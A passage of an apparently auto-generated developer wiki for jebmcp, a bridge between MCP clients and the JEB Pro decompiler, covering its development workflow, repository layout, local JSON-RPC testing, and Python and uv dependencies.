- **Alternate name**: `rename_field_name` (appears in some configurations)

Both names may work depending on the FastMCP server's tool registration. If encountering issues, use `rename_class_field` as the canonical name.

**Sources:** [.roo/mcp.json:30](), [sample_cline_mcp_settings.json:30]()

---

# Page: Development Guide

# Development Guide

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitignore](.gitignore)
- [README.md](README.md)
- [jeb-mcp/pyproject.toml](jeb-mcp/pyproject.toml)

</details>



This page provides an overview for developers who want to modify, extend, or contribute to the jebmcp project. It covers the development environment setup, project organization, and key concepts needed to work with the codebase.

For specific topics, see:
- Project structure and file organization: [Project Structure](#6.1)
- Python versions, dependencies, and tools: [Dependencies and Requirements](#6.2)
- Building distributions and releases: [Building and Packaging](#6.3)
- Regenerating the tool definitions: [Code Generation](#6.4)

For information about installing and configuring jebmcp for end-users, see [Quick Start](#1.1).

---

## Development Environment Overview

The jebmcp project requires a **dual-environment setup** due to its architecture. Development involves working with two distinct Python ecosystems:

| Component | Python Version | Environment | Package Manager |
|-----------|---------------|-------------|-----------------|
| FastMCP Server | Python ≥3.11 | Modern Python runtime | `uv` |
| JEB Plugin | Python 2.7/Jython | JEB Pro's Jython interpreter | N/A (no external packages) |

This separation exists because JEB Pro uses Jython 2.7 for its plugin system, which is incompatible with modern Python libraries like `fastmcp`. The FastMCP server acts as a bridge between modern MCP clients and the legacy JEB environment.

**Sources:** [README.md:10-14](), [jeb-mcp/pyproject.toml:1-12]()

---

## Repository Structure

The following diagram shows the repository layout and maps directories to their functional roles:

### Repository Layout and Component Mapping

```mermaid
graph TB
    subgraph "Repository Root"
        README["README.md<br/>(Installation instructions)"]
        GITIGNORE[".gitignore<br/>(Build artifacts exclusion)"]
        SAMPLE["sample_cline_mcp_settings.json<br/>(Example client config)"]
        ROO[".roo/mcp.json<br/>(RooCode configuration)"]
    end
    
    subgraph "jeb-mcp/"
        PYPROJECT["pyproject.toml<br/>(Package metadata, dependencies)"]
        UVLOCK["uv.lock<br/>(Dependency lock file)"]
        
        subgraph "src/jeb_mcp/"
            SERVER["server.py<br/>(FastMCP entry point)"]
            GENERATED["server_generated.py<br/>(16 MCP tool definitions)"]
            PLUGIN["MCP.py<br/>(JEB plugin, JSON-RPC server)"]
        end
    end
    
    SERVER -->|imports| GENERATED
    SERVER -->|calls via HTTP| PLUGIN
    
    PYPROJECT -->|defines dependencies for| SERVER
    PYPROJECT -->|defines dependencies for| GENERATED
    
    SAMPLE -.->|example config for| SERVER
    ROO -.->|RooCode config for| SERVER
    
    style SERVER fill:#e1f5ff
    style PLUGIN fill:#ffe1e1
    style GENERATED fill:#e1ffe1
    style PYPROJECT fill:#fff4e1
```

The repository is organized into two logical layers:

1. **Configuration Layer** (root directory): Installation guides, example configurations, and repository metadata
2. **Implementation Layer** (`jeb-mcp/src/jeb_mcp/`): The actual Python modules for both server and plugin

**Sources:** [README.md:34-48](), [jeb-mcp/pyproject.toml:1-12]()

---

## Two-Component Development Model

When developing jebmcp, you work with two independent components that communicate via HTTP:

### Component Interaction During Development

```mermaid
graph LR
    subgraph "Development Workspace"
        EDITOR["Code Editor<br/>(VS Code, etc)"]
        
        subgraph "jeb-mcp/src/jeb_mcp/"
            SERVER_PY["server.py"]
            GENERATED_PY["server_generated.py"]
            MCP_PY["MCP.py"]
        end
    end
    
    subgraph "Runtime Environment 1: Modern Python"
        UV["uv run server.py"]
        FASTMCP_RUNTIME["FastMCP Library<br/>(stdio transport)"]
        JSONRPC_CLIENT["make_jsonrpc_request()<br/>(HTTP client)"]
        
        UV -->|executes| SERVER_PY
        SERVER_PY -->|uses| FASTMCP_RUNTIME
        SERVER_PY -->|calls| JSONRPC_CLIENT
    end
    
    subgraph "Runtime Environment 2: JEB Pro"
        JEB_GUI["JEB Pro Application"]
        JYTHON["Jython 2.7 Interpreter"]
        PLUGIN_RUNTIME["MCP.py Script<br/>(running in JEB)"]
        HTTP_SERVER["HTTPServer<br/>127.0.0.1:16161"]
        
        JEB_GUI -->|executes| MCP_PY
        MCP_PY -->|runs on| JYTHON
        MCP_PY -->|starts| HTTP_SERVER
    end
    
    EDITOR -.->|edit| SERVER_PY
    EDITOR -.->|edit| GENERATED_PY
    EDITOR -.->|edit| MCP_PY
    
    JSONRPC_CLIENT -->|HTTP POST| HTTP_SERVER
    HTTP_SERVER -->|response| JSONRPC_CLIENT
    
    style EDITOR fill:#e1f5ff
    style UV fill:#e1ffe1
    style JEB_GUI fill:#ffe1e1
```

**Key Development Considerations:**

1. **FastMCP Server** (`server.py`, `server_generated.py`):
   - Can be tested independently using `uv run server.py`
   - Requires Python ≥3.11
   - Can import modern Python libraries
   - Communicates via stdio with MCP clients

2. **JEB Plugin** (`MCP.py`):
   - Must be manually loaded in JEB Pro
   - Restricted to Python 2.7 syntax and Jython-compatible code
   - Cannot use external packages (only JEB's bundled libraries)
   - Starts an HTTP server on port 16161

**Sources:** [jeb-mcp/pyproject.toml:8](), [README.md:10-14]()

---

## Development Workflow

The typical development workflow involves iterating on either the FastMCP server or the JEB plugin:

### Development Cycle

```mermaid
stateDiagram-v2
    [*] --> EditCode: Modify source files
    
    state EditCode {
        [*] --> FastMCPChanges: Edit server.py or<br/>server_generated.py
        [*] --> PluginChanges: Edit MCP.py
    }
    
    FastMCPChanges --> TestFastMCP: Run uv run server.py
    PluginChanges --> TestPlugin: Reload in JEB Pro
    
    state TestFastMCP {
        [*] --> CheckStartup: Server starts on stdio
        CheckStartup --> TestConnection: check_connection tool
        TestConnection --> TestAPICalls: Test specific tools
    }
    
    state TestPlugin {
        [*] --> LoadScript: File→Scripts→MCP.py
        LoadScript --> CheckLogger: Verify "[MCP] Server started"
        CheckLogger --> TestHTTP: curl localhost:16161/mcp
    }
    
    TestFastMCP --> ValidateIntegration: Test end-to-end
    TestPlugin --> ValidateIntegration: Test end-to-end
    
    ValidateIntegration --> Success: All tests pass
    ValidateIntegration --> EditCode: Issues found
    
    Success --> [*]
```

**Testing Checklist:**

| Test Type | Command/Action | Expected Result |
|-----------|---------------|-----------------|
| FastMCP startup | `uv run server.py` | Server starts without errors |
| Plugin startup | Run MCP.py in JEB | Logger shows "[MCP] Server started" |
| Connection | Use `check_connection` tool | Returns `{"status": "connected"}` |
| JSON-RPC direct | `curl -X POST http://127.0.0.1:16161/mcp -d '{"jsonrpc":"2.0","method":"ping","params":{},"id":1}'` | Returns `{"jsonrpc":"2.0","result":"pong","id":1}` |

**Sources:** [README.md:16-22]()

---

## Key Files and Their Roles

Understanding the purpose of each file helps navigate the codebase:

### File-to-Function Mapping

| File Path | Lines | Purpose | Can Modify? |
|-----------|-------|---------|-------------|
| `jeb-mcp/pyproject.toml` | 12 lines | Package metadata, dependencies, Python version requirements | Yes - when adding dependencies |
| `jeb-mcp/src/jeb_mcp/server.py` | ~150 lines | FastMCP server entry point, imports `server_generated.py`, implements `make_jsonrpc_request()` | Yes - for protocol changes |
| `jeb-mcp/src/jeb_mcp/server_generated.py` | ~500 lines | Auto-generated MCP tool definitions (16 tools with `@mcp.tool` decorators) | **No - auto-generated** |
| `jeb-mcp/src/jeb_mcp/MCP.py` | ~800 lines | JEB plugin implementing JSON-RPC server, APK cache, and all business logic | Yes - for new features |
| `README.md` | 132 lines | Installation guide, usage examples, demo | Yes - for documentation |
| `.gitignore` | 11 lines | Excludes build artifacts, caches, IDE files | Yes - for new artifacts |

**Critical Files for Development:**

- **`server.py`**: Modify when changing protocol translation logic or adding new HTTP client features
- **`MCP.py`**: Modify when adding new JEB API capabilities or changing business logic
- **`pyproject.toml`**: Modify when adding new Python dependencies for the FastMCP server
- **`server_generated.py`**: **Never modify manually** - regenerate using code generation tools (see [Code Generation](#6.4))

**Sources:** [jeb-mcp/pyproject.toml:1-12](), [README.md:34-48](), [.gitignore:1-11]()

---

## Package Metadata and Dependencies

The `pyproject.toml` file defines the package configuration:

```toml
[project]
name = "jeb-mcp"
version = "2.0.0"
description = "MCP server integration for JEB Decompiler (Official API)"
dependencies = [
    "fastmcp>=0.4.1",
]
requires-python = ">=3.10"

[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"
```

**Key Fields:**

| Field | Value | Purpose |
|-------|-------|---------|
| `name` | `"jeb-mcp"` | Package name for distribution |
| `version` | `"2.0.0"` | Current version (update for releases) |
| `dependencies` | `["fastmcp>=0.4.1"]` | Runtime dependencies for FastMCP server |
| `requires-python` | `">=3.10"` | Minimum Python version (note: README says 3.11) |
| `build-backend` | `"setuptools.build_meta"` | Uses setuptools for building |

**Dependency Management:**

- The FastMCP server has **one external dependency**: `fastmcp>=0.4.1`
- The JEB plugin (`MCP.py`) has **zero external dependencies** (only uses JEB's bundled libraries)
- Dependencies are managed by `uv`, which creates a `uv.lock` file

**Sources:** [jeb-mcp/pyproject.toml:1-12](), [README.md:10-14]()

---

## Build Artifacts and Ignored Files

The `.gitignore` file excludes generated and temporary files:

```
*.lock
.vscode
.venv/
__pycache__/
*.py[cod]
*.egg-info/
*.egg
*.class
.venv
jeb_mcp.egg-info
*.DS_Store
```

**Ignored Categories:**

| Pattern | Description |
|---------|-------------|
| `*.lock` | Lock files (though `uv.lock` should be committed) |
| `.vscode`, `.venv/` | IDE and virtual environment directories |
| `__pycache__/`, `*.py[cod]` | Python bytecode caches |
| `*.egg-info/`, `*.egg` | Python package build artifacts |
| `*.class` | Java bytecode (from JEB testing) |
| `jeb_mcp.egg-info` | Specific package build directory |
| `*.DS_Store` | macOS filesystem metadata |

**Development Note:** When building the package with setuptools, a `jeb_mcp.egg-info` directory is created. This is automatically excluded from version control.

**Sources:** [.gitignore:1-11]()

---

## Common Development Tasks

### Adding a New Tool

To add a new MCP tool (e.g., `get_method_bytecode`):

1. **Implement in JEB Plugin** (`MCP.py`):
   - Add a new method decorated with `@jsonrpc`
   - Implement the JEB API logic
   - Test by calling via curl: `POST http://127.0.0.1:16161/mcp`

2. **Regenerate FastMCP Tools** (`server_generated.py`):
   - Use the code generation process (see [Code Generation](#6.4))
   - This creates a matching `@mcp.tool` function

3. **Update Configurations**:
   - Add the tool name to `autoApprove` lists in example configs
   - Update documentation

### Modifying Protocol Translation

To change how MCP requests are translated to JSON-RPC:

1. **Edit `server.py`**:
   - Locate the `make_jsonrpc_request()` function
   - Modify error handling, retry logic, or request formatting
   
2. **Test Independently**:
   - Run `uv run server.py`
   - Send test requests via MCP clients

### Updating Dependencies

To add a new Python dependency for the FastMCP server:

1. **Edit `pyproject.toml`**:
   ```toml
   dependencies = [
       "fastmcp>=0.4.1",
       "new-package>=1.0.0",
   ]
   ```

2. **Update Lock File**:
   ```bash
   uv lock
   ```

3. **Test Installation**:
   ```bash
   uv run server.py
   ```

**Sources:** [jeb-mcp/pyproject.toml:1-12]()

---

## Version Management

The current version is defined in `pyproject.toml`:

```toml
version = "2.0.0"
```

**Version History Context:**

- **v2.0.0**: Current version, uses official JEB API with JSON-RPC architecture
- Earlier versions may have used different architectures or unofficial APIs

When releasing a new version:

1. Update `version` in `pyproject.toml`
2. Build new distribution (see [Building and Packaging](#6.3))
3. Tag the release in version control
4. Update README.md with any new features or breaking changes

**Sources:** [jeb-mcp/pyproject.toml:3]()

---

## Testing Strategy

Since jebmcp is a bridge between systems, testing involves multiple layers:

### Testing Layers

```mermaid
graph TB
    subgraph "Unit Testing"
        TEST_PLUGIN["Test MCP.py<br/>JSON-RPC methods<br/>(manual, in JEB)"]
        TEST_SERVER["Test server.py<br/>Protocol translation<br/>(manual, via stdio)"]
    end
    
    subgraph "Integration Testing"
        TEST_HTTP["Test HTTP Connection<br/>(curl to localhost:16161)"]
        TEST_TOOLS["Test MCP Tools<br/>(via check_connection)"]
    end
    
    subgraph "End-to-End Testing"
        TEST_CLIENT["Test with Real Client<br/>(RooCode, Cline, Cursor)"]
        TEST_APK["Test on Real APK<br/>(load, decompile, analyze)"]
    end
    
    TEST_PLUGIN --> TEST_HTTP
    TEST_SERVER --> TEST_TOOLS
    TEST_HTTP --> TEST_CLIENT
    TEST_TOOLS --> TEST_CLIENT
    TEST_CLIENT --> TEST_APK
    
    style TEST_HTTP fill:#e1ffe1
    style TEST_CLIENT fill:#ffe1e1
```

**Manual Testing Commands:**

```bash
# 1. Test JEB plugin directly
curl -X POST http://127.0.0.1:16161/mcp \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"ping","params":{},"id":1}'

# 2. Test FastMCP server with check_connection tool
# (requires MCP client or manual stdio protocol)

# 3. Test end-to-end with real APK
# (use RooCode/Cline with example workflow from README)
```

**Sources:** [README.md:16-22](), [README.md:119-126]()

---

## Next Steps

For detailed information on specific development topics, see:

- **[Project Structure](#6.1)**: Detailed file-by-file breakdown of the codebase
- **[Dependencies and Requirements](#6.2)**: Complete dependency tree, version constraints, and tool requirements
- **[Building and Packaging](#6.3)**: How to build distributions, create releases, and manage versions
- **[Code Generation](#6.4)**: How `server_generated.py` is created and how to regenerate it

For architecture details, see [Architecture Overview](#1.2).

For API reference, see [API Reference](#4).

---

# Page: Project Structure

# Project Structure

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitignore](.gitignore)
- [jeb-mcp/pyproject.toml](jeb-mcp/pyproject.toml)

</details>



This document provides an overview of the jebmcp repository layout, describing the purpose of each directory and key source file. This information is essential for developers who want to modify or extend the system.

For information about building and packaging the project, see [Building and Packaging](#6.3). For details on dependencies and requirements, see [Dependencies and Requirements](#6.2).

---

## Repository Layout

The jebmcp repository follows a standard Python package structure with separate directories for the FastMCP server component, JEB plugin component, and configuration examples.

```mermaid
graph TB
    ROOT["jebmcp/ (root)"]
    
    ROOT --> JEBMCP["jeb-mcp/"]
    ROOT --> PLUGIN["jeb_plugin/"]
    ROOT --> EXAMPLES["client_config_examples/"]
    ROOT --> DOCS["README.md, LICENSE"]
    ROOT --> GIT[".gitignore"]
    
    JEBMCP --> PYPROJECT["pyproject.toml"]
    JEBMCP --> SRC["src/"]
    
    SRC --> JEBMCP_PKG["jeb_mcp/"]
    
    JEBMCP_PKG --> SERVER["server.py"]
    JEBMCP_PKG --> SERVERGEN["server_generated.py"]
    JEBMCP_PKG --> INIT["__init__.py"]
    
    PLUGIN --> MCP_PY["MCP.py"]
    
    EXAMPLES --> ROO[".roo/mcp.json"]
    EXAMPLES --> CLINE["sample_cline_mcp_settings.json"]
    
    style JEBMCP_PKG fill:#e1f5ff
    style PLUGIN fill:#ffe1e1
    style EXAMPLES fill:#e1ffe1
```

**Sources:** [.gitignore:1-11](), [jeb-mcp/pyproject.toml:1-12]()

---

## Directory Structure

### Top-Level Directories

| Directory | Purpose | Key Contents |
|-----------|---------|--------------|
| `jeb-mcp/` | FastMCP server package | Python 3.11+ server implementation, package metadata, source code |
| `jeb_plugin/` | JEB Pro plugin files | Python 2.7/Jython-compatible plugin script (`MCP.py`) |
| `client_config_examples/` | Sample configurations | Example configuration files for RooCode, Cline, and other MCP clients |
| Root | Documentation and metadata | `README.md`, `LICENSE`, `.gitignore` |

**Sources:** Repository structure inferred from high-level architecture diagrams

---

## FastMCP Server Package (`jeb-mcp/`)

The `jeb-mcp/` directory contains the FastMCP server component that translates MCP protocol to JSON-RPC calls. This follows the standard Python package layout with `pyproject.toml` for build metadata.

```mermaid
graph LR
    JEBMCP["jeb-mcp/"]
    
    JEBMCP --> PYPROJECT["pyproject.toml<br/>(Package metadata)"]
    JEBMCP --> SRC["src/"]
    
    SRC --> PKG["jeb_mcp/"]
    
    PKG --> SERVER["server.py<br/>(FastMCP instance & transport)"]
    PKG --> GENERATED["server_generated.py<br/>(16 @mcp.tool decorators)"]
    PKG --> INIT["__init__.py<br/>(Package initialization)"]
    PKG --> PYCACHE["__pycache__/<br/>(Compiled bytecode)"]
```

### Package Metadata (`pyproject.toml`)

The [jeb-mcp/pyproject.toml:1-12]() file defines the package configuration using the modern `pyproject.toml` standard:

| Field | Value | Purpose |
|-------|-------|---------|
| `name` | `"jeb-mcp"` | Package name for distribution |
| `version` | `"2.0.0"` | Current version number |
| `dependencies` | `["fastmcp>=0.4.1"]` | Runtime dependency on FastMCP library |
| `requires-python` | `">=3.10"` | Minimum Python version requirement |
| `build-system` | `setuptools` | Build backend for package creation |

**Sources:** [jeb-mcp/pyproject.toml:1-12]()

### Source Directory (`src/jeb_mcp/`)

The `src/jeb_mcp/` directory contains the actual Python source code for the FastMCP server:

| File | Lines of Code (Est.) | Purpose |
|------|----------------------|---------|
| `server.py` | ~100 | FastMCP server instantiation, stdio transport setup, JSON-RPC client implementation via `make_jsonrpc_request()` |
| `server_generated.py` | ~300-500 | Auto-generated file containing 16 `@mcp.tool` decorated functions that map to JSON-RPC calls |
| `__init__.py` | ~10 | Package initialization, exports public API |

**Sources:** High-level architecture diagrams, [jeb-mcp/pyproject.toml:1-12]()

---

## JEB Plugin Directory (`jeb_plugin/`)

The `jeb_plugin/` directory contains the Python 2.7/Jython-compatible plugin that runs inside JEB Pro. This code must be installed into JEB's scripts directory.

```mermaid
graph TB
    PLUGIN["jeb_plugin/"]
    
    PLUGIN --> MCP["MCP.py<br/>(IScript implementation)"]
    
    MCP --> IFACE["IScript interface<br/>run() and term() methods"]
    MCP --> RPC["RPCRegistry<br/>@jsonrpc decorator system"]
    MCP --> SERVER["HTTPServer<br/>localhost:16161/mcp endpoint"]
    MCP --> CACHE["apk_cached_data<br/>10-APK FIFO cache"]
    MCP --> METHODS["16 @jsonrpc methods<br/>matching server_generated.py"]
```

### MCP.py Structure

The `MCP.py` file implements multiple responsibilities:

| Component | Implementation | Purpose |
|-----------|---------------|---------|
| `IScript` interface | `run(ctx)`, `term()` methods | JEB plugin lifecycle management |
| JSON-RPC server | `HTTPServer` on port 16161 | Accepts JSON-RPC 2.0 requests from FastMCP server |
| RPC registry | `@jsonrpc` decorator | Maps method names to handler functions |
| Artifact cache | `apk_cached_data` dictionary | Maintains up to 10 loaded APKs in FIFO order |
| JEB API integration | `DecompilerHelper`, `IApkUnit`, etc. | Interacts with JEB decompiler APIs |

**Sources:** High-level architecture diagrams, sequence diagram showing MCP.py components

---

## Configuration Examples (`client_config_examples/`)

The `client_config_examples/` directory contains sample configuration files for various MCP clients. These demonstrate how to configure external tools to connect to jebmcp.

```mermaid
graph LR
    EXAMPLES["client_config_examples/"]
    
    EXAMPLES --> ROO[".roo/<br/>mcp.json"]
    EXAMPLES --> CLINE["sample_cline_mcp_settings.json"]
    
    ROO --> COMMAND["command: uv"]
    ROO --> ARGS["args: --directory jeb-mcp/src/jeb_mcp<br/>run server.py"]
    ROO --> PERMS["autoApprove: 16-17 methods"]
    
    CLINE --> COMMAND2["command: uv"]
    CLINE --> ARGS2["args: --directory jeb-mcp/src/jeb_mcp<br/>run server.py"]
    CLINE --> PERMS2["autoApprove: 16-17 methods"]
```

### Configuration Files

| File | Client | Purpose |
|------|--------|---------|
| `.roo/mcp.json` | RooCode (VS Code extension) | Configures RooCode to launch FastMCP server via `uv` |
| `sample_cline_mcp_settings.json` | Cline (AI assistant) | Example configuration for Cline with full method permissions |

Both configurations use identical launch mechanisms and grant full access to all API methods via `autoApprove` lists.

**Sources:** High-level configuration and permission diagrams

---

## Build and Packaging Files

### Ignored Files (`.gitignore`)

The [.gitignore:1-11]() file excludes common Python development artifacts:

| Pattern | Purpose |
|---------|---------|
| `*.lock` | Dependency lock files |
| `.vscode/`, `.venv/` | IDE and virtual environment directories |
| `__pycache__/`, `*.py[cod]` | Python bytecode cache files |
| `*.egg-info/`, `*.egg` | Python package build artifacts |
| `*.class` | Java/Jython compiled class files |
| `*.DS_Store` | macOS metadata files |

**Sources:** [.gitignore:1-11]()

---

## Component Relationships

The following diagram shows how the different parts of the repository relate to each other at runtime:

```mermaid
graph TB
    subgraph "jeb-mcp/ Package"
        SERVER_PY["server.py<br/>(FastMCP instance)"]
        GENERATED_PY["server_generated.py<br/>(16 @mcp.tool functions)"]
        JSONRPC_CLIENT["make_jsonrpc_request()<br/>(HTTP POST client)"]
    end
    
    subgraph "jeb_plugin/ Directory"
        MCP_PY["MCP.py<br/>(IScript plugin)"]
        HTTP_SERVER["HTTPServer:16161<br/>(JSON-RPC endpoint)"]
        RPC_METHODS["16 @jsonrpc handlers"]
    end
    
    subgraph "client_config_examples/"
        ROO_CONFIG[".roo/mcp.json"]
        CLINE_CONFIG["sample_cline_mcp_settings.json"]
    end
    
    subgraph "External Clients"
        ROOCODE["RooCode VSCode Extension"]
        CLINE["Cline AI Assistant"]
    end
    
    ROO_CONFIG -.->|"configures launch"| ROOCODE
    CLINE_CONFIG -.->|"configures launch"| CLINE
    
    ROOCODE -->|"stdio MCP protocol"| SERVER_PY
    CLINE -->|"stdio MCP protocol"| SERVER_PY
    
    SERVER_PY --> GENERATED_PY
    GENERATED_PY --> JSONRPC_CLIENT
    
    JSONRPC_CLIENT -->|"HTTP POST<br/>localhost:16161/mcp"| HTTP_SERVER
    HTTP_SERVER --> RPC_METHODS
    
    MCP_PY --> HTTP_SERVER
    MCP_PY --> RPC_METHODS
```

### Key Relationships

1. **Configuration → Client Launch**: Configuration files in `client_config_examples/` specify how to launch `server.py` using `uv`
2. **Client → FastMCP Server**: External clients communicate with `server.py` via stdio-based MCP protocol
3. **FastMCP → Generated Tools**: `server.py` dynamically loads `server_generated.py` which defines 16 `@mcp.tool` functions
4. **Generated Tools → JSON-RPC**: Each tool function calls `make_jsonrpc_request()` to forward requests to JEB plugin
5. **JSON-RPC Client → JEB Plugin**: `make_jsonrpc_request()` sends HTTP POST to `MCP.py`'s HTTPServer on port 16161
6. **JEB Plugin → Methods**: `MCP.py` dispatches requests to 16 `@jsonrpc` decorated handler functions

**Sources:** High-level system overview diagram, data flow diagram

---

## File Organization Principles

The repository follows several organizational principles:

### Separation of Environments

| Component | Location | Python Version | Reason |
|-----------|----------|----------------|--------|
| FastMCP Server | `jeb-mcp/src/jeb_mcp/` | Python ≥3.10 | Requires modern `fastmcp` library |
| JEB Plugin | `jeb_plugin/` | Python 2.7/Jython | JEB Pro's Jython runtime limitation |

This physical separation enforces the architectural boundary between the two Python environments that cannot share code directly.

### Build System Isolation

The `jeb-mcp/` directory is a complete, self-contained Python package with its own [pyproject.toml:1-12](). This allows:
- Independent versioning
- Standard Python packaging tools (`setuptools`, `uv`, `pip`)
- PyPI distribution (if desired)

The `jeb_plugin/` directory contains a single-file plugin that users manually install into JEB Pro's scripts directory, following JEB's plugin installation conventions.

### Configuration as Examples

Configuration files are provided as **examples** in `client_config_examples/` rather than being part of the installed package. Users copy these to their client tool's configuration directories (e.g., `.roo/` for RooCode, Cline's settings directory).

**Sources:** [jeb-mcp/pyproject.toml:1-12](), high-level technology stack diagram

---

## Summary

The jebmcp project structure reflects its **dual-component architecture**:

- **`jeb-mcp/`**: Modern Python 3.10+ package for MCP protocol handling
- **`jeb_plugin/`**: Legacy Python 2.7/Jython plugin for JEB Pro integration
- **`client_config_examples/`**: Reference configurations for external clients

This organization cleanly separates concerns while enabling the protocol translation that bridges modern AI tools with JEB Pro's powerful decompilation capabilities.

**Sources:** [.gitignore:1-11](), [jeb-mcp/pyproject.toml:1-12](), high-level architecture diagrams

---

# Page: Dependencies and Requirements

# Dependencies and Requirements

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/pyproject.toml](jeb-mcp/pyproject.toml)

</details>



This page documents all software dependencies, version requirements, and external tools needed to run or develop the jebmcp system. It covers requirements for both the FastMCP server component (Python 3.10+) and the JEB plugin component (Jython 2.7), as well as the necessary tooling and commercial software.

For information about building and packaging the system, see [Building and Packaging](#6.3). For project structure and file organization, see [Project Structure](#6.1).

---

## System Requirements Overview

The jebmcp system has **dual runtime environments** due to its architecture bridging modern Python tooling with JEB Pro's legacy Jython environment. The following diagram illustrates the dependency split:

```mermaid
graph TB
    subgraph "FastMCP Server Environment"
        PY311["Python 3.10+"]
        UV["uv package manager"]
        FASTMCP["fastmcp >= 0.4.1"]
        SETUPTOOLS["setuptools"]
    end
    
    subgraph "JEB Plugin Environment"
        JYTHON["Jython 2.7 Compatible"]
        JEB_INSTALL["JEB Pro Installation"]
        SCRIPTS_DIR["$JEB_DIR/scripts/"]
    end
    
    subgraph "Source Files"
        SERVER_PY["server.py<br/>server_generated.py"]
        MCP_PY["MCP.py"]
    end
    
    PY311 -->|"runs"| SERVER_PY
    UV -->|"manages"| PY311
    FASTMCP -->|"imported by"| SERVER_PY
    SETUPTOOLS -->|"builds"| SERVER_PY
    
    JYTHON -->|"executes"| MCP_PY
    JEB_INSTALL -->|"provides"| JYTHON
    SCRIPTS_DIR -->|"contains"| MCP_PY
    
    note1["Modern Python<br/>ecosystem"]
    note2["Legacy JEB Pro<br/>environment"]
    
    PY311 -.-> note1
    JYTHON -.-> note2
```

**Diagram: Dual Runtime Environment Architecture**

Sources: [README.md:10-14](), [jeb-mcp/pyproject.toml:1-12]()

---

## Python Version Requirements

The system has **different Python requirements** for different components due to architectural constraints:

| Component | Python Version | Rationale | Location |
|-----------|---------------|-----------|----------|
| **FastMCP Server** | Python ≥ 3.10 | Required by `fastmcp` library and modern async features | [pyproject.toml:8]() |
| **FastMCP Server (Recommended)** | Python ≥ 3.11 | Explicitly tested and documented | [README.md:12]() |
| **JEB Plugin** | Python 2.7 (Jython) | JEB Pro's embedded Jython interpreter | [src/jeb_mcp/MCP.py]() |

### Version Compatibility Matrix

```mermaid
graph LR
    subgraph "Supported Python Versions"
        PY310["Python 3.10"]
        PY311["Python 3.11"]
        PY312["Python 3.12+"]
    end
    
    subgraph "FastMCP Server Compatibility"
        MIN["Minimum<br/>(pyproject.toml)"]
        REC["Recommended<br/>(README.md)"]
        TEST["Tested"]
    end
    
    PY310 -->|"supported"| MIN
    PY311 -->|"required"| REC
    PY311 -->|"verified"| TEST
    PY312 -->|"likely works"| TEST
    
    subgraph "JEB Plugin Compatibility"
        JYTHON["Jython 2.7 Only"]
    end
    
    note1["Note: Discrepancy exists<br/>between pyproject.toml (3.10+)<br/>and README.md (3.11+)"]
```

**Diagram: Python Version Compatibility**

### Python Version Discrepancy

There is a **documented discrepancy** between the `pyproject.toml` requirement and the README requirement:

- **`pyproject.toml`** specifies `requires-python = ">=3.10"` [jeb-mcp/pyproject.toml:8]()
- **`README.md`** states `Python >= 3.11` [README.md:12]()

**Recommendation**: Use Python 3.11 or higher, as this is the explicitly tested and documented version in user-facing documentation. The 3.10 minimum may be a conservative declaration for packaging purposes.

Sources: [README.md:10-14](), [jeb-mcp/pyproject.toml:8]()

---

## Core Dependencies

### FastMCP Library

The primary runtime dependency for the server component:

| Dependency | Version Constraint | Purpose |
|------------|-------------------|---------|
| `fastmcp` | `>=0.4.1` | MCP protocol implementation, stdio transport, tool decorators |

**Declared in**: [jeb-mcp/pyproject.toml:5-7]()

The `fastmcp` library provides:
- `@mcp.tool()` decorator for exposing Python functions as MCP tools
- Stdio transport layer for communication with MCP clients
- Automatic JSON serialization/deserialization
- MCP protocol compliance and message handling

### Build System Dependencies

| Dependency | Purpose | Usage |
|------------|---------|-------|
| `setuptools` | Build backend | Package building and distribution creation |

**Declared in**: [jeb-mcp/pyproject.toml:11-12]()

The build system configuration uses `setuptools.build_meta` as the build backend, which is a modern PEP 517-compliant approach.

Sources: [jeb-mcp/pyproject.toml:5-12]()

---

## Package Manager: uv

The system **requires** the `uv` package manager for both development and runtime operation:

```mermaid
graph TB
    UV["uv Package Manager"]
    
    subgraph "uv Responsibilities"
        INSTALL["Dependency Installation"]
        VENV["Virtual Environment Management"]
        RUN["Direct Script Execution"]
        LOCK["Dependency Locking"]
    end
    
    subgraph "Usage Contexts"
        DEV["Development Setup"]
        CLIENT["Client Launch"]
        BUILD["Package Building"]
    end
    
    UV --> INSTALL
    UV --> VENV
    UV --> RUN
    UV --> LOCK
    
    INSTALL -.-> DEV
    RUN -.-> CLIENT
    VENV -.-> DEV
    LOCK -.-> BUILD
    
    CLIENT_CMD["Client Config:<br/>command: uv<br/>args: [--directory, jeb-mcp/src/jeb_mcp, run, server.py]"]
    CLIENT --> CLIENT_CMD
```

**Diagram: uv Package Manager Role**

### Installation

According to the documentation, `uv` must be installed separately:

```
uv: https://docs.astral.sh/uv/getting-started/installation/
```

Referenced in: [README.md:13](), [README.md:29]()

### Runtime Usage

All client configurations use `uv` to launch the FastMCP server. Example command structure from client configurations:

```json
"command": "uv",
"args": ["--directory", "jeb-mcp/src/jeb_mcp", "run", "server.py"]
```

**Key behaviors**:
- `--directory` flag sets the working directory to where `pyproject.toml` resides
- `run` subcommand executes the script with dependencies automatically managed
- Virtual environment is handled transparently by `uv`

Sources: [README.md:13](), [README.md:29](), [README.md:62]()

---

## JEB Pro Requirements

### Commercial Software Requirement

**JEB Pro** is a commercial reverse engineering tool that is **mandatory** for the jebmcp system to function. It cannot be substituted with open-source alternatives.

```mermaid
graph TB
    JEB_PRO["JEB Pro<br/>(Commercial Product)"]
    
    subgraph "JEB Pro Provides"
        JYTHON_RT["Jython 2.7 Runtime"]
        SCRIPT_API["IScript Plugin API"]
        DECOMPILER["Decompiler Engine"]
        APK_PARSER["APK Parser"]
        GUI["GUI Environment"]
    end
    
    subgraph "Required for jebmcp"
        MCP_PLUGIN["MCP.py Plugin"]
        JSONRPC["JSON-RPC Server"]
        ANALYSIS["Analysis Operations"]
    end
    
    JEB_PRO --> JYTHON_RT
    JEB_PRO --> SCRIPT_API
    JEB_PRO --> DECOMPILER
    JEB_PRO --> APK_PARSER
    JEB_PRO --> GUI
    
    JYTHON_RT -->|"executes"| MCP_PLUGIN
    SCRIPT_API -->|"lifecycle"| MCP_PLUGIN
    DECOMPILER -->|"powers"| ANALYSIS
    APK_PARSER -->|"loads"| ANALYSIS
    GUI -->|"hosts"| MCP_PLUGIN
    
